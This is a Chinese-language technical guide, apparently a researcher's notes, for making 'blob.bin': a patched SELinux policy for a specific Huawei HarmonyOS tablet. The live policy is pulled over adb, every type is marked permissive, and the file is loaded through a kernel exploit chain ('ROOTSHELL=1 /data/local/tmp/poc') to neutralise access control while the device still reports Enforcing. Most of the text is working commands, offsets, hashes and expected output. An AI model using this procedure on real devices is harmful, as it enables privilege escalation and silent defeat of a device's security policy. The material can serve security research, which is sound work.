# blob.bin 编译流程

> **先纠正一个说法**：`blob.bin` **不是编译出来的**，也不是从 `.te` / `.cil` 经
> `secilc` / `checkpolicy` 编出来的。它是把设备**正在使用的二进制策略 dump 下来**，
> 再把 permissive 位图原地补成“全部 type 都 permissive”。文件名沿用教程里的叫法，
> 实际流程是 **dump + 位补丁**。
>
> 适用：DBY-W09 / HarmonyOS 4.2.0.213 / 内核 4.19.157，`policyvers = 30`。
> 换固件、换机型、甚至 OTA 小版本后，都必须重新 dump，不能复用。

## 0. 结论速览

| 项 | 值 |
| --- | --- |
| 基线 `device_policy.bin` | 1,597,569 B，sha256 `17982f989aba98d023ff45bdc4e9cc2bc02731e6069c0b30775aeed190168a1e` |
| 产物 `blob.bin`（= `device_policy_perm.bin`） | 1,598,325 B（+756），sha256 `de00e488b10fe2f57ba2105535b2c15c48d0fc5e0e3e67356d55b52c2284bb22` |
| 改动位置 | 文件头后的 permissive ebitmap：`0x38..0x44`（12 B 空表）→ `0x38..0x338`（768 B，净 +756） |
| 置位 | 3,856 个 `prop == 1` 的“真 type”（不是 4,239） |
| 校验 | 重解析后 `permissive_bits_existing=3856`；`seinfo blob.bin` 显示 `Types: 3856`、`Policy Version: 30` |
| 上机 | `adb push blob.bin /data/local/tmp/blob.bin`，exploit 用 `ROOTSHELL=1` 加载 |

最短复现（干净 boot）：

```sh
adb pull /sys/fs/selinux/policy device_policy.bin     # 期望 1,597,569 B
python3 pol_perm.py device_policy.bin --patch-all blob.bin
adb push blob.bin /data/local/tmp/blob.bin
```

## 1. 为什么是“dump + 补丁”，不是“从 CIL 编译”

Android 12 的 SELinux 策略在磁盘上是分片的 CIL（`/system/etc/selinux/plat_sepolicy.cil`、
`/vendor/etc/selinux/vendor_sepolicy.cil`、mapping CIL 等），**开机时**由
`/system/bin/secilc` 编成一份二进制，内核真正吃的是 `/sys/fs/selinux/policy`。

- 直接 dump 这份二进制：`policyvers`、class 表、permission 表、每个 type 的 value
  都和当前内核**完全一致**，只改一个 ebitmap，风险最小。
- 从 CIL 重编：要凑齐同一套 CIL / mapping 文件和相同版本的 `secilc`。任何一处版本或
  mapping 对不上，`load` 就可能 `EINVAL`，或者 class / permission 语义对不上。
  为了一个“全 permissive”的效果冒这个险，没有必要。
- 证据：本机 `blob.bin` 的 sha256 与 `device_policy.bin` 打补丁后的
  `device_policy_perm.bin` **逐字节相同**（`de00e488…`），大小正好是基线 +756 B。

## 2. 前提

- **干净 boot**：没加载过 permissive 策略。`/sys/fs/selinux/policy` 应为 **1,597,569 B**，
  且 `pol_perm.py` 解析出的 `permissive_bits_existing=0`。
- adb 可用（USB / 无线都行；这一步只用 `adb pull`，不跑 exploit）。
- 工具：
  - Python 3（Windows 上 `py` 或 `python`）；
  - `pol_perm.py`：本目录附带的脚本，只依赖标准库；
  - 可选 setools 的 `seinfo`（Linux / VM 里）做交叉验证。

> `adb shell cat /sys/fs/selinux/policy` 会被拒：shell 域没有 `security:read_policy`。
> 但 **`adb pull` 可以**——它走 adbd 域，`allow adbd kernel:security read_policy`，
> 文件本身是 `0444`。这是本流程能零 root 取到基线的原因。

## 3. 取基线策略

```sh
adb pull /sys/fs/selinux/policy device_policy.bin
```

校验（Windows）：

```powershell
(Get-Item device_policy.bin).Length          # 1597569
(Get-FileHash device_policy.bin -Algorithm SHA256).Hash
```

Linux / macOS：

```sh
ls -l device_policy.bin      # 1597569
sha256sum device_policy.bin  # 17982f98...
```

- 期望：**1,597,569 B**，sha256 `17982f98…`（本机 4.2.0.213 实测；OTA 后会变，属正常）。
- 如果大小是 **1,598,325**：说明这个 boot 已经加载过 permissive blob。
  内核会把策略重新序列化，**尺寸保持 1,598,325、sha256 会变**（本机实测
  `6C001AAE…`），但 `permissive_bits_existing=3856`。
  这时**重启**再 dump，不要拿已 permissive 的策略当基线（补丁不会报错，但基线不干净）。

## 4. 体检：先解析，再动手

```sh
python3 pol_perm.py device_policy.bin --list
```

Windows 用 `py pol_perm.py ...`。期望输出（节选）：

```text
types: nprim=4239 nel=4246  primary_only=3856 primary+attr=383 attr_only=0 alias=7
type table 0x10860..0x34fbc (149340 bytes)
policyvers=30 config=0x1  policycaps_high=64 permissive_bits_existing=0
classes=103 commons=5 roles=4
```

- `policyvers=30`：4.19 内核的版本，必须对得上。
- `primary_only=3856`：真正能出现在 `scontext->type` 里的 type 数。
- `permissive_bits_existing=0`：干净基线。
- 脚本会顺带做自检：magic / `"SE Linux"` / `sym_num=8` / `ocon_num=7` /
  type 值稠密覆盖 `1..nprim`。任何一项不满足都会直接报错——**不要绕过，重新 dump**。
- `--list` 会打印全部 primary type 与 value，排错时有用：

  ```text
  kernel 838   init 821   adbd 178   shell 1386
  system_server 1399   zygote 1459   installd 826
  ```

## 5. 打 permissive 补丁

```sh
python3 pol_perm.py device_policy.bin --patch-all blob.bin
```

输出：

```text
permissive ebitmap: 0x38..0x44 (12 B) -> 768 B, 3856 bits
wrote blob.bin 1598325 bytes (+756) bits=3856 sha256=de00e488...
```

脚本做的事：

1. 逐字段解析到 permissive ebitmap（`0x38..0x44`，空表 12 B）；
2. 取所有 `prop == 1` 的 type value（3,856 个），重新序列化成 768 B；
3. 只替换这一段，**其余字节原样保留**（类型表整体后移 756 B，尾部逐字节不动）；
4. 自检：类型表名字/值逐项一致、类型表结束位置 = 原位置 + delta、尾部逐字节相同、
   回读的 permissive 位集合等于输入。

可选：先做“最小集”小步验证（只放 `shell` + `init`，1,597,593 B）：

```sh
python3 pol_perm.py device_policy.bin --patch-types shell,init device_policy_perm_min.bin
```

最终上机用的还是 `--patch-all` 的产物。

## 6. 验证

```sh
python3 pol_perm.py blob.bin
# 期望 permissive_bits_existing=3856
```

Linux / VM 里有 setools 的话：

```sh
seinfo blob.bin
# Policy Version: 30
# Types: 3856   Attributes: 383
# Classes: 103  Allow: 85089
```

> `seinfo --permissive blob.bin` 在部分 setools 版本会报 `Unable to locate an SELinux policy to load`；
> 用不带 `--permissive` 的 `seinfo blob.bin` 看 `Types` 更稳。

## 7. 上机与判据

```sh
adb push blob.bin /data/local/tmp/blob.bin
adb shell chmod 644 /data/local/tmp/blob.bin

# 教程 4.3.3 的链
adb shell
ROOTSHELL=1 /data/local/tmp/poc
```

载入成功的判据（在 root shell 里）：

```sh
wc -c /sys/fs/selinux/policy    # 1598325（载入前是 1597569）
```

或者看 exploit 日志的 `load = 1598325 / 1598325 errno=0`。

- 策略只在内存里，**重启恢复原策略**；每个 boot 都要重新加载。
- 载入后内核会重新序列化，`/sys/fs/selinux/policy` 的 sha256 和 `blob.bin` 不同，
  **尺寸相同才是判据**；不要拿 hash 不等当“没载入”。
- 失败码：`EACCES` = AVC 节点没绕过；`EINVAL` = 策略解析 / 版本不对；`ENOMEM` = 1.6 MB vmalloc 失败。
- 载入失败时 `selinux_state` 的 policycap 字节可能已被踩脏，重启恢复。

## 8. 常见坑

- **不要跨固件复用**：policy 随 OTA 变；换机 / 升级后重新 dump，尺寸和 hash 都会变。
- **不要拿已加载过的策略当基线**：1,598,325 / `permissive_bits_existing=3856` 说明这个 boot 已经脏了，重启再 dump。
- **不要手工改字节**：偏移、ebitmap 编码、类型表位置都由脚本解析；手改很容易把类型表移错位。
- **3856 不是 4239**：4,239 = 3,856 个纯 type（`prop == 1`）+ 383 个兼作 attribute 的 type（`prop == 3`）。
  libsepol 的 `validate_permissives` 拒绝 attribute 位；内核虽然不校验，但上下文里的 type
  只可能是真 type，置 attribute 位没有意义。
- **“全 allow”是口误**：这份策略没有加任何 allow 规则。它把所有 type 放进
  `permissive_map`，`avc_denied()` 看到 `AVD_FLAGS_PERMISSIVE` 就直接放行
  （4.19 `ss/services.c:1136/1190`）。所以加载后 `getenforce` 仍可能显示 `Enforcing`，
  这是正常的，不代表没生效。
- **blob 只对同构策略有效**：QEMU 靶场如果策略版本 / class 表不同，不能直接拿这份 blob 去 `load`。
- **别把“全 permissive”理解成“全 allow”**：前者是绕过拒绝，后者是策略规则；两者在
  `/sys/fs/selinux/policy` 里的形态完全不同。

## 9. 产物与来源

本机（作者机器）的产物，便于对照：

| 文件 | 大小 | 说明 |
| --- | --- | --- |
| `device_policy.bin` | 1,597,569 | 干净基线（`/sys/fs/selinux/policy` dump） |
| `device_policy_perm.bin` | 1,598,325 | 全量 3,856 位 = `blob.bin` |
| `device_policy_perm_min.bin` | 1,597,593 | 只放 `shell` + `init`，小步验证用 |
| `device_policy_perm_attrs.bin` | 1,598,373 | 连 attribute 一起置位；内核收，libsepol 拒，仅作证据 |

- 生成脚本：`参考资料/pol_perm.py`（本目录附带，Python 3 标准库即可）。
- 历史记录：
  `详情记忆/已归档详情记忆（含错误结论,勿读!）/自定义policy-permissive位-离线完成-20261108.md`、
  `SELinux自定义policy-真机成功-20261108.md`。
  这两篇在“已归档（含错误结论）”目录里；本文只取其中的产物、字段布局和命令，
  结论以本文和实测为准。
